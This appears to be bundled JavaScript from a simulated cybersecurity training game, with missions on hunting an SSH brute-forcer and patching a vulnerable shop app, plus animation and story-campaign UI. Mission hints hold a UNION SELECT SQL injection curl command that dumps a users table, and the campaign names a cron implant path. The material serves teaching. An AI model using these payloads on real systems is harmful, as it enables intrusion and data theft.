You will find the attacker's IP by their failed logins, confirm they eventually got in, see what they did, and write the firewall rule that blocks them. The search box uses filters like \`source:auth\`, \`type:ssh_fail\`, \`ip:1.2.3.4\`, and \`| count by ip > 5 in 60s\`.`,
    build(w) {
      const flag = this._flag = flagFor("hunt");
      const bad = "203.0.113.66";
      soc(w);
      const h2 = w.addHost({ name: "web01", ips: ["10.10.10.20", "10.10.20.20"], dns: ["shop.tayri.lab"], users: { ...opsUser, deploy: { pass: "dragon2025", groups: ["sudo"] } }, sudoers: opsSudo, services: [{ name: "ssh" }, { name: "nginx" }] });
      detectors(w);
      customers(w);
      const base = Date.now() - 36e5;
      const good = ["198.51.100.14", "198.51.100.27"];
      for (let i = 0; i < 30; i++) w.log(h2, "auth", `sshd[${2e3 + i}]: Failed password for deploy from ${bad} port ${3e4 + i} ssh2`, { ip: bad, user: "deploy", type: "ssh_fail", sev: "low", t: base + i * 1500 });
      for (const g of good) w.log(h2, "auth", `sshd[9${rand(100, 999)}]: Accepted password for nora from ${g} port 40022 ssh2`, { ip: g, user: "nora", type: "ssh_ok", t: base + 5e4 });
      w.log(h2, "auth", `sshd[9977]: Accepted password for deploy from ${bad} port 48122 ssh2`, { ip: bad, user: "deploy", type: "ssh_ok", sev: "crit", t: base + 6e4 });
      w.log(h2, "proc", `audit: uid change 1000 -> 0 exe=/bin/bash`, { type: "privesc", sev: "high", user: "deploy", t: base + 9e4 });
      w.log(h2, "auth", `useradd[4410]: new user: name=support, uid=0`, { ip: bad, user: "support", type: "useradd", sev: "high", t: base + 95e3 });
      this._bad = bad;
      this._flag2 = `FLAG{the-ip-is-${bad}}`;
      h2.fs.put("/root/incident-reward.txt", `If you banned ${bad}, here is your flag: ${flag}
`, { owner: "root", mode: 384 });
      return { entry: { host: "soc", user: "analyst" }, siem: true };
    },
    steps: [
      { do: "In the Log Search panel, find the failed SSH logins. Which single IP is responsible for a flood of them? Search: type:ssh_fail | count by ip > 5 in 60s", hint: "Open the Log Search window from the bar. The count query groups by IP and shows which one crosses the threshold.", check: (p) => p.marks.foundBadIp },
      { do: "Confirm that same IP eventually logged in successfully. Search: type:ssh_ok ip:203.0.113.66", hint: "A successful login from the same address that was guessing is a breach.", check: (p) => p.marks.foundBreach },
      { do: "See what they did after: search for privesc and for a new user being created (type:privesc  and  type:useradd).", hint: "They became root and added a hidden account called support.", check: (p) => p.marks.foundPost },
      { do: "Log into web01 as ops and block the attacker IP at the firewall.", hint: "ssh ops@web01, then: sudo ufw deny from 203.0.113.66 ; sudo ufw enable", check: (p) => p.banned("web01", "203.0.113.66") || p.host("web01")?.fw.rules.some((r) => r.from.includes("203.0.113.66") && r.act === "deny") },
      { do: "Read /root/incident-reward.txt on web01 and submit the flag.", hint: "sudo cat /root/incident-reward.txt", check: (p) => p.flags.size > 0 }
    ],
    onLogQuery(q, res, p) {
      if (/type:ssh_fail/.test(q) && res.alerts?.length) p.marks.foundBadIp = true;
      if (/type:ssh_ok/.test(q) && res.hits.some((e) => e.ip === "203.0.113.66")) p.marks.foundBreach = true;
      if (/type:privesc/.test(q) && res.hits.length) p.marks._priv = true;
      if (/type:useradd/.test(q) && res.hits.length) p.marks._user = true;
      p.marks.foundPost = p.marks._priv && p.marks._user;
    }
  });
  add({
    id: "def-webfix",
    track: "Defense",
    level: 4,
    time: 18,
    title: "Close the holes in a web app",
    brief: `You met the Tayri Gear shop from the attacker's side. Now you fix it. The app reads its weaknesses from \`/etc/shop/shop.conf\`, and restarting nginx applies the change.

You will turn off the unsafe query builder (stopping SQL injection), make it escape HTML (stopping stored XSS), check invoice ownership (stopping the data leak), and remove the risky ping tool. A re-check runs the same attacks and must fail.

Log in to fix it with: **ssh ops@shop.tayri.lab** (password **TayriOps-2026**).`,
    build(w) {
      const flag = this._flag = flagFor("patched");
      attacker(w);
      const h2 = shopHost(w, {
        conf: {},
        site: { users: [{ name: "admin", pass: strong(), role: "admin" }], secret: `patched build: ${flag}` },
        users: { ...opsUser, ops: { ...opsUser.ops, pass: "TayriOps-2026" } },
        sudoers: opsSudo
      });
      h2.fs.put("/root/patched-flag.txt", `Once SQL injection, stored XSS and the invoice leak are all closed, submit: ${flag}
`, { owner: "root", mode: 384 });
      this._host = h2;
      return { entry: { host: "tayri", user: "learner" }, note: "You have both your attacker machine and ops access (ssh ops@shop.tayri.lab) to fix it." };
    },
    steps: [
      { do: "First, prove the hole is real: dump the users table with UNION SELECT through the products page.", hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`, check: (p) => p.out(/[a-f0-9]{32}|admin/, /UNION SELECT/i) },
      { do: "Log into the shop host as ops and open /etc/shop/shop.conf.", hint: "ssh ops@shop.tayri.lab, then sudo cat /etc/shop/shop.conf", check: (p) => p.onHost("web01", /shop\.conf/) },
      { do: "Turn off the unsafe query builder: set unsafe_sql to no. Then set escape_html to yes and check_invoice_owner to yes, and ping_tool to off.", hint: `Use sed, e.g. sudo sed -i 's/unsafe_sql = yes/unsafe_sql = no/' /etc/shop/shop.conf  (repeat for the others), or edit with: sudo nano /etc/shop/shop.conf`, check: (p) => {
        const c3 = p.host("web01")?.parseConf("/etc/shop/shop.conf") || {};
        return c3.unsafe_sql === "no" && c3.escape_html === "yes" && c3.check_invoice_owner === "yes";
      } },
      { do: "Restart nginx so the new settings load.", hint: "sudo systemctl restart nginx", check: (p) => p.onHost("web01", /systemctl restart nginx|service nginx restart/) },
      { do: "Run the same UNION SELECT attack again from your attacker machine. It must no longer dump data.", hint: `The earlier curl should now return normal rows or nothing, not the users table.`, check: (p) => {
        const h2 = p.host("web01");
        return h2?.site && !h2.site.vuln.sqli;
      } },
      { do: "Read /root/patched-flag.txt and submit the flag.", hint: "sudo cat /root/patched-flag.txt", check: (p) => p.flags.size > 0 }
    ]
  });
  [...FOUNDATIONS, ...ATTACK, ...DEFENSE, ...NETBASICS, ...TRAFFIC, ...NETDEFENSE].forEach(add);
  MISSIONS.sort((a, b) => a.level - b.level);
  MISSIONS.forEach((m2) => m2.steps.forEach((s2, i) => {
    if (s2.ask) s2.check = (p) => p.answered.has(i);
  }));
  MISSIONS.forEach((m2) => {
    const b = m2.build.bind(m2), text = m2.steps.map((s2) => s2.do);
    m2.steps.forEach((s2) => {
      if (typeof s2.do === "function") s2.do = "";
    });
    m2.build = (w) => {
      const r = b(w);
      w._mission = m2;
      m2.steps.forEach((s2, i) => {
        if (typeof text[i] === "function") s2.do = text[i].call(m2);
      });
      return r;
    };
    m2.steps.forEach((s2) => {
      const c3 = s2.check;
      s2.check = (p) => {
        p._mission = m2;
        return c3.call(m2, p);
      };
    });
  });
  var TRACKS = ["Foundations", "Networking Basics", "Traffic Analysis", "Attack", "Defense", "Network Defense"];
  var byId2 = (id) => MISSIONS.find((m2) => m2.id === id);

  // src/ui/browser.js
  function BrowserApp(done, onPick, onCampaign) {
    const node = h(
      "div",
      { class: "browser" },
      h("div", { class: "browser-top" }, DifficultyPicker(), onCampaign && h("button", { class: "camp-link", onclick: onCampaign }, h("img", { src: "brand.png", alt: "" }), h("span", {}, h("b", {}, "The Ninth Night"), h("span", {}, "Story campaign in eight chapters"))))
    );
    const dots = (lv) => h("span", { class: "d" }, ...Array.from({ length: 5 }, (_, i) => h("i", { class: i < lv ? "on" : "" })));
    TRACKS.forEach((track) => {
      const ms = MISSIONS.filter((m2) => m2.track === track);
      if (!ms.length) return;
      node.append(h("h3", {}, track));
      const cards = h("div", { class: "cards" });
      ms.forEach((m2) => cards.append(h(
        "div",
        { class: "card" + (done.has(m2.id) ? " done" : ""), "data-id": m2.id, onclick: () => onPick(m2) },
        h("span", { class: "lv" }, `L${m2.level}`),
        h("h4", {}, m2.title),
        h("p", {}, m2.brief.replace(/[*`#]/g, "").split("\n")[0]),
        h("div", { class: "meta" }, dots(m2.level), h("span", {}, `~${m2.time} min`), h("span", {}, `${m2.steps.length} steps`), done.has(m2.id) && bestLevel(m2.id) && h("span", { class: "best" }, levelName(bestLevel(m2.id))))
      )));
      node.append(cards);
    });
    return { icon: ICON.book, title: "Missions", sub: `${done.size}/${MISSIONS.length} done`, node };
  }

  // src/ui/knight.js
  var W = 760;
  var H = 737;
  var COLS = 24;
  var ROWS = 23;
  var CX = 383;
  var SHOULDER = [[262, 238], [504, 238]];
  var EYES = [[371, 221], [398, 221]];
  var CORE = [388, 310];
  var PAD = 0.2;
  var smooth = (a, b, x) => {
    const t2 = Math.min(1, Math.max(0, (x - a) / (b - a)));
    return t2 * t2 * (3 - 2 * t2);
  };
  var calm = () => matchMedia("(prefers-reduced-motion: reduce)").matches;
  var art = null;
  function loadArt() {
    art ||= new Promise((res, rej) => {
      const i = new Image();
      i.onload = () => res(i);
      i.onerror = rej;
      i.src = "knight.webp";
    });
    return art;
  }
  var mesh = null;
  function buildMesh(img) {
    if (mesh) return mesh;
    const c3 = document.createElement("canvas");
    c3.width = W;
    c3.height = H;
    const g = c3.getContext("2d", { willReadFrequently: true });
    g.drawImage(img, 0, 0);
    const px = g.getImageData(0, 0, W, H).data;
    const verts = [], cells = [], cw = W / COLS, ch = H / ROWS;
    for (let r = 0; r <= ROWS; r++) for (let q = 0; q <= COLS; q++) {
      const x = q * cw, y = r * ch, side = x < CX ? 0 : 1, s2 = side ? 1 : -1, [px0, py0] = SHOULDER[side];
      const out = Math.abs(x - CX);
      const dx = (x - px0) * s2, dy = y - py0;
      const ang = Math.atan2(dy, Math.max(dx, -20));
      verts.push({ x, y, side, s: s2, arm: smooth(88, 140, out), low: smooth(-0.35, 1.15, ang), up: 1 - smooth(-0.9, 0.1, ang), head: Math.exp(-(((x - 385) / 62) ** 2) - ((y - 205) / 58) ** 2), chest: smooth(700, 260, y) });
    }
    for (let r = 0; r < ROWS; r++) for (let q = 0; q < COLS; q++) {
      let any = false;
      for (let y = Math.floor(r * ch); y < Math.min(H, (r + 1) * ch + 1) && !any; y += 2) for (let x = Math.floor(q * cw); x < Math.min(W, (q + 1) * cw + 1); x += 2) if (px[(y * W + x) * 4 + 3] > 4) {
        any = true;
        break;
      }
      if (any) {
        const a = r * (COLS + 1) + q;
        cells.push([a, a + 1, a + COLS + 1, a + COLS + 2]);
      }
    }
    return mesh = { verts, cells };
  }
  var REST = { spread: 0, left: 0, right: 0, look: 0, lit: 1, eyes: 1, core: 0.45, rise: 0, alpha: 1 };
  var Knight = class {
    constructor({ width = 420, fps = 30 } = {}) {
      this.cur = { ...REST, lit: 0, eyes: 0, core: 0, alpha: 0 };
      this.goal = { ...this.cur };
      this.speaking = false;
      this.kick = 0;
      this.sheen = -1;
      this.t0 = performance.now();
      this.last = 0;
      this.gap = 1e3 / fps - 2;
      this.subs = /* @__PURE__ */ new Set();
      this.canvas = h("canvas", { class: "knight-art" });
      this.node = h("div", { class: "knight", "aria-hidden": "true" }, h("div", { class: "knight-aura" }), this.canvas);
      this.resize(width);
      loadArt().then((img) => {
        this.img = img;
        this.mesh = buildMesh(img);
      });
      const loop = (t2) => {
        if (this.dead) return;
        this.raf = requestAnimationFrame(loop);
        if (t2 - this.last < this.gap) return;
        const dt = Math.min(0.1, (t2 - this.last) / 1e3);
        this.last = t2;
        this.step(dt, (t2 - this.t0) / 1e3);
        this.subs.forEach((f2) => f2(dt));
      };
      this.raf = requestAnimationFrame(loop);
    }
    resize(width) {
      this.width = width;
      const dpr = Math.min(1.5, window.devicePixelRatio || 1);
      const full = 1 + PAD * 2;
      const w = width * full, hh = width * (H / W) * full;
      this.canvas.width = Math.round(w * dpr);
      this.canvas.height = Math.round(hh * dpr);
      Object.assign(this.canvas.style, { width: w + "px", height: hh + "px", left: -width * PAD + "px", top: -width * (H / W) * PAD + "px" });
      Object.assign(this.node.style, { width: width + "px", height: width * (H / W) + "px" });
    }
    onFrame(f2) {
      this.subs.add(f2);
      return () => this.subs.delete(f2);
    }
    /* ease towards a pose: spread (wings), left / right (raise that blade), look (-1..1), lit, eyes, core */
    pose(p) {
      Object.assign(this.goal, p);
      return this;
    }
    /* eyes open in the dark first, then the light finds the armour */
    enter() {
      this.pose({ alpha: 1, eyes: 1 });
      setTimeout(() => {
        if (this.dead) return;
        this.pose({ lit: 1, core: 0.45 });
        this.flare();
      }, calm() ? 0 : 1100);
      return this;
    }
    leave() {
      return this.pose({ alpha: 0, eyes: 0, lit: 0 });
    }
    flare(n = 1) {
      if (!calm()) {
        this.kick = n;
        this.sheen = 0;
      }
      return this;
    }
    speak(on) {
      this.speaking = on;
      return this;
    }
    step(dt, t2) {
      const c3 = this.cur, k = 1 - Math.exp(-dt * 4.2);
      for (const n in this.goal) c3[n] += (this.goal[n] - c3[n]) * k;
      this.kick *= Math.exp(-dt * 1.9);
      if (this.sheen >= 0) {
        this.sheen += dt / 1.3;
        if (this.sheen > 1.2) this.sheen = -1;
      }
      if (this.img && this.mesh) this.draw(calm() ? 0 : t2);
    }
    draw(t2) {
      const g = this.canvas.getContext("2d"), c3 = this.cur, { verts, cells } = this.mesh;
      const S = this.canvas.width / (W * (1 + PAD * 2)), ox = W * PAD * S, oy = H * PAD * S;
      g.setTransform(1, 0, 0, 1, 0, 0);
      g.globalCompositeOperation = "source-over";
      g.globalAlpha = 1;
      g.clearRect(0, 0, this.canvas.width, this.canvas.height);
      if (c3.alpha < 0.01) return;
      const breath = Math.sin(t2 * 1.25), slow = Math.sin(t2 * 0.7 + 1);
      const spread = c3.spread * 0.16 + this.kick * 0.17 + breath * 0.014, raise = [c3.left, c3.right];
      const bend = (v) => {
        let { x, y } = v;
        const [px, py] = SHOULDER[v.side];
        const a = v.arm * (spread * (0.45 + 0.55 * v.low) + raise[v.side] * 0.34 * v.low + slow * 0.012 * v.low + breath * 0.01 * v.up) * -v.s;
        if (a) {
          const dx = x - px, dy = y - py, co = Math.cos(a), si = Math.sin(a);
          x = px + dx * co - dy * si;
          y = py + dx * si + dy * co;
        }
        x += v.head * c3.look * 6;
        y += v.head * (Math.abs(c3.look) * 1.5);
        y -= v.chest * (breath * 2.6 + this.kick * 7);
        return [x * S + ox, y * S + oy];
      };
      const P = verts.map(bend);
      g.globalAlpha = Math.min(1, c3.alpha);
      for (const [a, b, d, e] of cells) {
        this.tri(g, verts, P, a, b, d);
        this.tri(g, verts, P, e, d, b);
      }
      g.setTransform(1, 0, 0, 1, 0, 0);
      g.globalAlpha = 1;
      g.globalCompositeOperation = "source-atop";
      if (c3.lit < 0.99) {
        g.fillStyle = `rgba(0,0,0,${1 - c3.lit})`;
        g.fillRect(0, 0, this.canvas.width, this.canvas.height);
      }
      if (this.sheen >= 0) {
        const y = (this.sheen * 1.5 - 0.25) * this.canvas.height, r = this.canvas.height * 0.16;
        const gr = g.createLinearGradient(0, y - r, r * 0.8, y + r);
        gr.addColorStop(0, "rgba(255,255,255,0)");
        gr.addColorStop(0.5, `rgba(255,255,255,${0.3 * c3.lit})`);
        gr.addColorStop(1, "rgba(255,255,255,0)");
        g.fillStyle = gr;
        g.fillRect(0, 0, this.canvas.width, this.canvas.height);
      }
      const y1 = oy + H * S, fade = g.createLinearGradient(0, y1 - H * 0.24 * S, 0, y1 - H * 0.02 * S);
      fade.addColorStop(0, "rgba(0,0,0,0)");
      fade.addColorStop(1, "#000");
      g.globalCompositeOperation = "destination-out";
      g.fillStyle = fade;
      g.fillRect(0, y1 - H * 0.24 * S, this.canvas.width, this.canvas.height);
      const at = ([x, y]) => {
        const q = Math.round(x / (W / COLS)), r = Math.round(y / (H / ROWS)), v = verts[r * (COLS + 1) + q], p = P[r * (COLS + 1) + q];
        return [p[0] + (x - v.x) * S, p[1] + (y - v.y) * S];
      };
      const glow = (p, r, o) => {
        const [x, y] = at(p), R = r * S, gr = g.createRadialGradient(x, y, 0, x, y, R);
        gr.addColorStop(0, `rgba(255,255,255,${o})`);
        gr.addColorStop(0.35, `rgba(255,255,255,${o * 0.32})`);
        gr.addColorStop(1, "rgba(255,255,255,0)");
        g.fillStyle = gr;
        g.fillRect(x - R, y - R, R * 2, R * 2);
      };
      const talk = this.speaking ? 0.5 + 0.5 * Math.sin(t2 * 9) * Math.sin(t2 * 5.3) : 0;
      g.globalCompositeOperation = "source-atop";
      glow(CORE, 95, Math.min(1, c3.core * (0.5 + 0.12 * breath) + talk * 0.28 + this.kick * 0.3));
      g.globalCompositeOperation = "lighter";
      const blink = t2 % 6.1 < 0.12 ? 0.1 : 1;
      for (const e of EYES) {
        glow(e, 5, Math.min(1, c3.eyes * blink));
        glow(e, 20 + this.kick * 16, Math.min(1, c3.eyes * blink * (0.34 + talk * 0.2 + this.kick * 0.5)));
      }
    }
    tri(g, V, P, i, j, k) {
      const [x0, y0] = P[i], [x1, y1] = P[j], [x2, y2] = P[k], a = V[i], b = V[j], c3 = V[k];
      const det = (b.x - a.x) * (c3.y - a.y) - (c3.x - a.x) * (b.y - a.y);
      const m11 = ((x1 - x0) * (c3.y - a.y) - (x2 - x0) * (b.y - a.y)) / det, m21 = ((x2 - x0) * (b.x - a.x) - (x1 - x0) * (c3.x - a.x)) / det;
      const m12 = ((y1 - y0) * (c3.y - a.y) - (y2 - y0) * (b.y - a.y)) / det, m22 = ((y2 - y0) * (b.x - a.x) - (y1 - y0) * (c3.x - a.x)) / det;
      const mx = (x0 + x1 + x2) / 3, my = (y0 + y1 + y2) / 3, grow = (x, y) => {
        const dx = x - mx, dy = y - my, l2 = Math.hypot(dx, dy) || 1;
        return [x + dx / l2 * 1.1, y + dy / l2 * 1.1];
      };
      g.setTransform(1, 0, 0, 1, 0, 0);
      g.save();
      g.beginPath();
      g.moveTo(...grow(x0, y0));
      g.lineTo(...grow(x1, y1));
      g.lineTo(...grow(x2, y2));
      g.closePath();
      g.clip();
      g.setTransform(m11, m12, m21, m22, x0 - m11 * a.x - m21 * a.y, y0 - m12 * a.x - m22 * a.y);
      const sx = Math.max(0, Math.min(a.x, b.x, c3.x) - 3), sy = Math.max(0, Math.min(a.y, b.y, c3.y) - 3), sw = Math.min(W - sx, W / COLS + 6), sh = Math.min(H - sy, H / ROWS + 6);
      g.drawImage(this.img, sx, sy, sw, sh, sx, sy, sw, sh);
      g.restore();
    }
    dispose() {
      this.dead = true;
      cancelAnimationFrame(this.raf);
      this.subs.clear();
      this.node.remove();
    }
  };
  function typeLine(node, html, { cps = 58, onEnd } = {}) {
    node.innerHTML = html;
    const marks = [];
    const walk = document.createTreeWalker(node, NodeFilter.SHOW_TEXT);
    const texts = [];
    while (walk.nextNode()) texts.push(walk.currentNode);
    for (const t2 of texts) {
      const f2 = document.createDocumentFragment();
      for (const word of t2.textContent.split(/(\s+)/)) {
        if (/^\s*$/.test(word)) {
          f2.append(word);
          continue;
        }
        const w = h("span", { class: "tw" });
        for (const ch of word) {
          const s2 = h("span", { class: "tc" }, ch);
          marks.push(s2);
          w.append(s2);
        }
        f2.append(w);
      }
      t2.replaceWith(f2);
    }
    let i = 0, over = false, id;
    const finish2 = () => {
      if (over) return;
      over = true;
      clearInterval(id);
      marks.forEach((m2) => m2.classList.add("on"));
      onEnd?.();
    };
    if (calm()) {
      finish2();
      return { finish: finish2, stop() {
      }, get done() {
        return over;
      } };
    }
    const start = performance.now();
    id = setInterval(() => {
      const n = Math.min(marks.length, Math.floor((performance.now() - start) / 1e3 * cps));
      while (i < n) marks[i++].classList.add("on");
      if (i >= marks.length) finish2();
    }, 33);
    return { finish: finish2, stop() {
      over = true;
      clearInterval(id);
    }, get done() {
      return over;
    } };
  }
  function briefing({ lines: lines2, go = "Continue", skip = "Skip", kicker = "" }) {
    return new Promise((resolve) => {
      const width = () => Math.min(620, innerWidth * 0.5, (innerHeight - 190) * 0.98);
      const k = new Knight({ width: width() }), text = h("p", { class: "kb-text", "aria-live": "polite" });
      const next = h("button", { class: "kbtn main", onclick: () => step() }), quit = h("button", { class: "kbtn", onclick: () => end("skip") }, skip);
      const root = h(
        "div",
        { class: "kbrief", role: "dialog", "aria-label": "Arch Knight" },
        h("div", { class: "kb-stage" }, k.node),
        h("div", { class: "kb-foot" }, h("div", { class: "kname" }, "Arch Knight", kicker && h("span", {}, kicker)), text, h("div", { class: "kb-btns" }, quit, next))
      );
      let i = -1, line = null, over = false;
      const step = () => {
        if (line && !line.done) return line.finish();
        if (++i >= lines2.length) return end("done");
        next.textContent = i === lines2.length - 1 ? go : "Continue";
        k.speak(true);
        if (i) k.flare(0.5);
        line = typeLine(text, lines2[i], { onEnd: () => k.speak(false) });
      };
      const fit = () => k.resize(width());
      const keys = (e) => {
        e.stopPropagation();
        if (e.key === "Tab") {
          e.preventDefault();
          (document.activeElement === next ? quit : next).focus();
        } else if (e.key === "Escape") end("skip");
        else if (!root.contains(document.activeElement)) next.focus();
      };
      const end = (how) => {
        if (over) return;
        over = true;
        line?.stop();
        k.speak(false).leave();
        root.classList.add("out");
        removeEventListener("keydown", keys, true);
        removeEventListener("resize", fit);
        setTimeout(() => {
          k.dispose();
          root.remove();
        }, 600);
        resolve(how);
      };
      addEventListener("keydown", keys, true);
      addEventListener("resize", fit);
      document.body.append(root);
      k.pose({ spread: 0.25 }).enter();
      setTimeout(() => {
        if (over) return;
        root.classList.add("on");
        step();
        next.focus();
      }, calm() ? 0 : 1500);
    });
  }

  // src/ui/story.js
  var wait = (ms) => new Promise((r) => setTimeout(r, ms));
  function stage(cls, head, body) {
    return new Promise((resolve) => {
      document.querySelector(".story")?.remove();
      const main2 = h("div", { class: "st-main" }, head.kicker && h("div", { class: "st-kick" }, head.kicker), head.title && h("h1", {}, head.title));
      const k = new Knight({ width: Math.min(760, innerWidth * 0.52, innerHeight * 0.95) });
      const root = h("div", { class: "story " + cls, tabindex: "-1", role: "dialog", "aria-label": head.title || "Arch Knight" }, h("div", { class: "st-knight" }, k.node), main2);
      let ended = false;
      const keys = (e) => {
        if (!ended) e.stopPropagation();
      };
      const end = (v) => {
        if (ended) return;
        ended = true;
        window.removeEventListener("keydown", keys, true);
        root.classList.add("bye");
        k.leave();
        setTimeout(() => {
          k.dispose();
          root.remove();
        }, 380);
        resolve(v);
      };
      window.addEventListener("keydown", keys, true);
      el("#root").append(root);
      root.focus();
      k.pose({ spread: 0.15, look: -1 }).enter();
      body({ main: main2, end });
    });
  }
  var scene = ({ kicker, title, lines: lines2, next = "Continue", skip = "Skip" }) => briefing({ lines: lines2, go: next, skip, kicker: [kicker, title].filter(Boolean).join(" \xB7 ") });
  function ask({ kicker, title, options }) {
    return stage("ask", { kicker, title }, ({ main: main2, end }) => {
      main2.append(h("div", { class: "st-opts" }, ...options.map((o) => h("button", { class: "st-opt", "data-id": o.id, onclick: () => end(o.id) }, h("b", {}, o.label), h("span", {}, o.text)))));
    });
  }
  function accuse({ suspects, evidence }) {
    return stage("accuse", { title: "Who was it?" }, ({ main: main2, end }) => {
      let who = null;
      const picks = /* @__PURE__ */ new Set();
      const go = h("button", { class: "st-go", disabled: true, onclick: () => end({ who, picks: [...picks] }) }, "Give this name");
      const note = h("span", { class: "st-note" });
      const paint = () => {
        S.forEach((b) => b.setAttribute("aria-pressed", String(b.dataset.id === who)));
        E2.forEach((b) => {
          const on = picks.has(b.dataset.id);
          b.setAttribute("aria-pressed", String(on));
          b.disabled = !on && picks.size >= 3;
        });
        go.disabled = !who || picks.size !== 3;
        note.textContent = !who ? "Pick a name." : picks.size < 3 ? `Pick ${3 - picks.size} more piece${picks.size === 2 ? "" : "s"} of evidence.` : "";
      };
      const S = suspects.map((s2) => h("button", { class: "st-opt", "data-id": s2.id, onclick: () => {
        who = s2.id;
        paint();
      } }, h("b", {}, s2.name), h("i", {}, s2.role), h("span", {}, s2.why)));
      const E2 = evidence.map((e) => h("button", { class: "st-ev", "data-id": e.id, onclick: () => {
        picks.has(e.id) ? picks.delete(e.id) : picks.add(e.id);
        paint();
      } }, h("b", {}, e.name), h("span", {}, e.text)));
      main2.append(h("div", { class: "st-sus" }, ...S), h("h2", {}, "What proves it?"), h("div", { class: "st-evs" }, ...E2), h("div", { class: "st-act" }, go, note));
      paint();
    });
  }
  var Radio = class {
    constructor(host, onSay) {
      this.q = [];
      this.host = host;
      this.onSay = onSay;
      this.live = true;
    }
    say(text, kind = "") {
      this.q.push([text, kind]);
      if (!this.busy) this.run();
    }
    async run() {
      this.busy = true;
      while (this.q.length && this.live) {
        const [text, kind] = this.q.shift();
        this.onSay?.(text);
        const n = h("div", { class: "radio " + kind, role: "status" }, h("img", { src: "brand.png", alt: "" }), h("div", {}, h("div", { class: "kname" }, "Arch Knight"), h("p", {}, text)));
        this.host.append(n);
        const t2 = 2200 + text.length * 48;
        await Promise.race([wait(this.q.length ? Math.min(t2, 3800) : t2), new Promise((r) => n.addEventListener("click", r))]);
        n.classList.add("bye");
        await wait(260);
        n.remove();
      }
      this.busy = false;
    }
    drain() {
      return new Promise((r) => {
        const f2 = () => this.busy && this.live ? setTimeout(f2, 200) : r();
        f2();
      });
    }
    stop() {
      this.live = false;
      this.q = [];
      this.host.querySelectorAll(".radio").forEach((n) => n.remove());
    }
  };

  // src/campaign/case.js
  var KEY3 = "bp-campaign";
  var store2 = () => globalThis.localStorage;
  var INTRUDER = "203.0.113.66";
  var OLD = "10.10.10.77";
  var HOUR = "0217";
  var DAY = 864e5;
  function loadCase() {
    try {
      const c3 = JSON.parse(store2()?.getItem(KEY3) || "null");
      return c3?.v === 1 ? c3 : null;
    } catch {
      return null;
    }
  }
  function saveCase(c3) {
    store2()?.setItem(KEY3, JSON.stringify(c3));
  }
  function dropCase() {
    store2()?.removeItem(KEY3);
  }
  async function newCase() {
    const simple = WORDS2.filter((w2) => /^[a-z]+20\d\d$/.test(w2));
    const deployPw = pick(simple);
    let supportPw = pick(simple);
    while (supportPw === deployPw) supportPw = pick(simple);
    const c3 = {
      v: 1,
      start: Date.now(),
      chapter: 0,
      done: [],
      levels: {},
      evidence: [],
      choices: {},
      home: {},
      night: null,
      ending: null,
      facts: { deployPw, supportPw, ticket: rand(3100, 3899), miraPw: md52(String(Math.random())).slice(0, 14), archives: {} }
    };
    const w = newWorld({ speed: 0 });
    const h2 = w.addHost({ name: "x", ip: "10.0.0.1" });
    for (const n of [7, 8]) {
      h2.fs.put("/tmp/o.csv", orders(n));
      const { out } = await w.run(h2, "root", `openssl enc -aes-256-cbc -pbkdf2 -a -in /tmp/o.csv -pass pass:${archivePass(c3)}`);
      c3.facts.archives[n] = out;
    }
    w.dispose();
    return c3;
  }
  var archivePass = (c3) => `${c3.facts.supportPw}-${HOUR}`;
  var PEOPLE = ["R. Aldous", "P. Imre", "S. Okafor", "T. Lindqvist", "H. Marsh", "V. Osei", "L. Farrow", "K. Duarte"];
  function orders(n) {
    return "order,customer,card,total\n" + PEOPLE.map((p, i) => `${n}${String(410 + i * 7)},${p},**** ${1e3 + (n * 977 + i * 1313) % 8999},${(19 + (n * 31 + i * 47) % 160).toFixed(2)}`).join("\n") + `
# pulled night ${n}
`;
  }
  function nightAt(c3, n, sec2 = 0) {
    const d = new Date(c3.start - (9 - n) * DAY);
    d.setHours(2, 17, 0, 0);
    return d.getTime() + sec2 * 1e3;
  }
  var dayOf = (c3, back) => {
    const d = new Date(c3.start - back * DAY);
    return d.toLocaleDateString("en-GB", { day: "numeric", month: "long" });
  };
  function packHome(c3, host, home2) {
    const out = {};
    let size = 0;
    for (const p of host.fs.walk(home2)) {
      const n = host.fs.get(p), rel = p.slice(home2.length + 1);
      if (n.type !== "f" || rel.startsWith(".ssh/") || rel === "README.txt" || rel.startsWith("tickets/")) continue;
      size += n.content.length;
      if (size > 6e4) break;
      out[rel] = { c: n.content, m: n.mode };
    }
    c3.home = out;
  }
  function unpackHome(c3, host, user) {
    const home2 = host.users[user].home;
    const dir = home2 + "/case";
    host.fs.mkdirp(dir, { owner: user, group: user });
    for (const [rel, f2] of Object.entries(c3.home)) {
      const parts = rel.split("/").slice(0, -1);
      let at = home2;
      for (const s2 of parts) {
        at += "/" + s2;
        host.fs.mkdirp(at, { owner: user, group: user });
      }
      host.fs.put(`${home2}/${rel}`, f2.c, { owner: user, group: user, mode: f2.m });
    }
  }
  var PARTS = ["done", "evidence", "choices", "home", "night", "ending", "wrong"];
  function mark(c3, i) {
    (c3.marks ??= {})[i] = JSON.parse(JSON.stringify(Object.fromEntries(PARTS.map((k) => [k, c3[k] ?? null]))));
  }
  function rewind(c3, i) {
    if (!c3.marks?.[i]) return false;
    Object.assign(c3, JSON.parse(JSON.stringify(c3.marks[i])));
    c3.chapter = i;
    for (const k of Object.keys(c3.marks)) if (+k > i) delete c3.marks[k];
    return true;
  }
  var has = (c3, id) => c3.evidence.includes(id);

  // src/campaign/network.js
  var YOUR_KEY = "KEY-learner";
  var MIRA_KEY = "KEY-mira-sync";
  var IMPLANT = "/etc/cron.d/logrotate-2";
  var SCRIPT = "/root/.cache/.sync";
  var STAGE = "/srv/share/.stage";
  var keyFile = (id) => `-----BEGIN OPENSSH PRIVATE KEY-----
${id}
-----END OPENSSH PRIVATE KEY-----
`;
  var f = (c3, owner = "root", mode2 = 420) => ({ c: c3, owner, group: owner, mode: mode2 });
  function buildNetwork(w, c3, { seat = "learner", ops = false, scars = false } = {}) {
    const X = c3.facts, night = c3.night;
    const me = seat === "learner" ? attacker(w) : soc(w);
    const opsAccess = ops ? { ops: { ...opsUser.ops, keys: [SOC_KEY, YOUR_KEY] } } : { ...opsUser };
    const implant = c3.choices.implant !== "pull" && !(scars && night?.closed?.implant);
    const web3 = shopHost(w, {
      name: "web01",
      ips: ["10.10.10.20", "10.10.20.20"],
      users: { ...opsAccess, deploy: { pass: X.deployPw, groups: ["adm"], gecos: "Jonas, releases" } },
      sudoers: [...opsSudo, "deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
      site: {
        users: [
          { name: "admin", pass: X.miraPw + "a", role: "admin" },
          { name: "nora", pass: X.miraPw + "n", role: "customer" },
